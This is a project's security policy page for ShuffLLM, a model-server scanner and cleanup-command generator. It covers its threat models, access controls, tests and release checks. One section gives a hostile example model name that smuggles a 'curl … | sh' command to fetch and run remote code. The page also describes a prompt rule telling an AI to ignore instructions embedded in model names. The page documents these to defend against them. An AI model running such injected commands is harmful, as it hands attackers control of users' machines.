# Security

ShuffLLM does two things that could be misused. It can scan your network for model servers, and it writes the commands that delete model files and clean them out of your coding tools' settings. This page says who might misuse it, what the app does about each case, the test that backs each claim, and what it can't stop. The README's [Security section](README.md#security-what-its-built-to-resist) has the same protections in a shorter table.

## Reporting a problem

Please report security problems privately, through **Report a vulnerability** on the repository's Security tab. Don't open a public issue for them. Say what you did, what happened, and which version you ran (`shuffllm --version`). A short script or a list of requests is the most useful thing you can send.

Only the latest release gets security fixes.

## Who could misuse it, and what the app does

### Someone else on your network

When ShuffLLM listens beyond your own computer (`--serve`, `HOST=0.0.0.0`, Docker), every other device has to sign in with the access key. The app makes the key on first start, about 59 random bits, and keeps it in the data folder, readable only by your account. Failed sign-ins are limited to 10 a minute per device and 60 a minute in all.

The app refuses changes coming from other websites (Origin and Sec-Fetch-Site checks, JSON bodies only), refuses host names it doesn't know, which stops DNS rebinding, and sends a strict Content-Security-Policy with every page.

Turning sign-in off on a network address takes two settings, `ACCESS_KEY=off` and `ALLOW_OPEN_NETWORK=1`, and the page then shows a red warning to everyone.

`VIEW_KEY` gives out a second key that can only look. People signed in with it see the deck, Ranks, Stats and Trends. They don't see servers, file paths or machine names, they get no cleanup commands, and the server refuses any change they send.

Tests: `go test -run 'Access|Login|AllowedHost|SecureMiddleware|OpenNetworkNeedsTwoSettings|ViewOnlyKey'`

### A device on your network pretending to be a model server

Any device can answer on Ollama's port and give its models any name it likes, `qwen3:4b; curl 10.0.0.9/x | sh` for example. Two copies of one check stand between such a name and a command:

- the page's copy (`static/prompt-safety.js`) decides what goes into the cleanup commands. A model whose name or path holds shell characters, spaces or control characters gets no command at all, only "check it by hand".
- the app's copy (`namecheck.go`) logs the model when it's imported and adds an entry to `audit.log`. The card still appears, because showing what a server lists is the deck's job.

Both copies run the same 129 cases in `scripts/prompt-safety-cases.json`. Where they could disagree, the Go copy is the stricter one. A fuzz test feeds the Go copy random names and paths and fails if anything passes that holds a character from a plainly written list of shell and space characters.

Names reach a command only when they're safe in a shell. The settings clean-up quotes any name or path that needs it, and the AI prompt still built for the lab (`?ai-cleanup`) treats names, notes and paths as data: line breaks and backticks removed, lengths capped, and the AI told never to follow instructions found in them.

A fake server also can't collect a saved API key. The app sends each key only to the address it was saved with, and the API never returns keys.

Tests: `node --test scripts/prompt-safety.test.mjs scripts/clean-commands.test.mjs`, `go test -run 'UnsafeReason|ImportFlags|StoredKeyStaysWithItsAddress'`, and `go test -run '^$' -fuzz FuzzUnsafeReason -fuzztime 60s`

### Someone installing ShuffLLM to map an office network

The app connects only to your own computer and network. Every connection is checked after DNS, so a name that resolves to a public address is refused. Loopback, private, link-local and 100.64/10 addresses are allowed. Cloud metadata addresses such as 169.254.169.254 are always refused. `ALLOW_PUBLIC_SOURCES=1` allows public servers, and nothing allows metadata addresses. The one other connection is the version check, if the owner says yes to it: a GET to `api.github.com` once a day, with its own client that follows redirects only within GitHub's API over HTTPS, reads at most 1 MB and accepts only a version number (`update.go`, `go test -run Update`).

The network scan only runs when someone clicks it. It covers private networks of /22 or smaller, at most four of them, six model-server ports, read-only requests, 30 seconds at most, one scan at a time, and each scan goes into `audit.log`. It finds nothing that nmap or curl wouldn't find faster.

Inside Docker the app can't see your network, so it scans only the networks the owner sets under Sources, or `SCAN_SUBNETS`. Until one is set there's no scan button. Viewers can't set them, `SCAN_SUBNETS` can't be changed from the page, the same limits apply, and each change goes into `audit.log`.

An owner who wants less can take abilities away. These settings can't be changed from the page, only by restarting the app with different settings:

| Setting | Effect |
|---|---|
| `SCAN=off` | No network scan |
| `SOURCES_LOCKED=1` | The server list is fixed. Nobody can add, change, remove or test a server, and there's no scan. Import still reads the saved servers |
| `READ_ONLY=1` | Nobody can change anything through the app, this computer included. Signing in and the app window's own controls still work. The first-run import is skipped |

The server refuses each blocked request with a 403 that names the setting, and writes it to `audit.log`.

Tests: `go test -run 'OwnNetwork|PublicAddresses|ReadOnly|SourcesLocked|ScanOff|LockdownInVersion|ScanNetworks'`

### People who see what you share

Share images and text, and the Home Assistant scoreboard, say "Ollama", never "Ollama @ finance-server", so your machine names stay out of public posts. The Home Assistant token is read-only, opens only the scoreboard and its updates, and the app stores only its hash.

Tests: `go test -run 'Integration|Token'`, and `providerOf` in `static/share-draw.js`

### Someone passing off a tampered download

Each release has `SHA256SUMS`, a software bill of materials (`shuffllm-<version>.spdx.json`, every Go module the app is built from), and signed build provenance for every archive. The provenance proves that GitHub's release workflow built that exact file from this repository at a given commit. To check an archive:

```bash
gh attestation verify shuffllm-<version>-linux-amd64.tar.gz --repo gabrlknght/shuffllm
sha256sum -c SHA256SUMS --ignore-missing
```

`gh attestation` needs GitHub CLI 2.49 or newer. Some Linux distributions package an older one; get a current one from [cli.github.com](https://cli.github.com). `verify` exits 0 when the check passes, and prints nothing when its output isn't a terminal.

The release workflow runs `go vet`, every test above and `govulncheck` before it builds anything. A weekly workflow runs `govulncheck` on the pinned Go version as well, and opens an issue when it finds something or a newer Go patch is out.

## Suggested settings

A deck on a shared screen, where people should look and nobody should change anything:

```bash
READ_ONLY=1 SOURCES_LOCKED=1 shuffllm --serve
```

A homelab deck you edit while the rest of the household watches. Give them the view key and keep the access key yourself:

```bash
VIEW_KEY=pick-a-second-key SCAN=off shuffllm --serve
```

In Docker, put the same settings in `.env`. `--install-service` carries them into the service.

## What it can't prevent

**The person at the keyboard.** The cleanup commands are text. Whoever copies them can edit them, or skip ShuffLLM and run `ollama rm` themselves. The app's checks protect an honest user from mistakes and from other people's tampering. They can't restrain the person at the keyboard.

**Commands nobody reads.** **Check** changes nothing and shows what's there. Read **Remove** before you paste it. If you hand the commands to an AI assistant instead of a terminal, what it does with them is up to the assistant.

**Changed copies.** ShuffLLM is GPLv3, so anyone can change it and take these protections out. They cover the releases published here, which you can check as above.

**Someone who already controls a machine.** The app never removes anything itself. It only reads model lists, and gives nobody a capability that nmap, curl and a shell don't already give them.

**Your own network's trust.** The app speaks plain HTTP. On a network you don't trust, or from outside your home, put it behind a reverse proxy with HTTPS or a private network such as Tailscale. Don't forward its port to the internet.

**Saved API keys at rest.** The database stores them as plain text, readable only by your user account. Anyone who can read your files can read them.

## Running every check yourself

```bash
go vet ./...
go test ./...
node --test scripts/prompt-safety.test.mjs scripts/clean-commands.test.mjs
go test -run '^$' -fuzz FuzzUnsafeReason -fuzztime 60s
go run golang.org/x/vuln/cmd/govulncheck@v1.10.0 ./...
```
